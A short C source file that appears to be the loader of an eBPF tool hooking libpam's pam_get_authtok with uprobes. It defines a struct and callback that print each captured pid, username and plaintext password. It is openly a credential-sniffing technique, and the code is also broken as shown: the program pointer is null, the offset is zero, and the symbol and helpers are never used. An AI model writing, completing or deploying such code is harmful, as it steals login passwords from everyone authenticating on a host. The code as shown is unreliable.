#include <stdio.h>
#include <sys/resource.h>
#include <bpf/libbpf.h>

struct event { unsigned pid; char username[32]; char password[64]; };

static int on_event(void *ctx, void *data, unsigned long sz) {
    struct event *e = data;
    (void)ctx; (void)sz;
    fprintf(stderr, "%u %s %s\n", e->pid, e->username, e->password);
    return 0;
}

static int raise_memlock(void) {
    struct rlimit limit = {
        .rlim_cur = RLIM_INFINITY,
        .rlim_max = RLIM_INFINITY,
    };
    return setrlimit(RLIMIT_MEMLOCK, &limit);
}

int main(void) {
    const char *libpam = "/lib/libpam.so";
    const char *symbol = "pam_get_authtok";
    int offset = 0;
    struct bpf_program *prog = 0;
    (void)libpam; (void)symbol; (void)offset; (void)on_event; (void)raise_memlock;
    bpf_program__attach_uprobe(prog, false, -1, libpam, offset);
    bpf_program__attach_uprobe(prog, true, -1, libpam, offset);
    return 0;
}
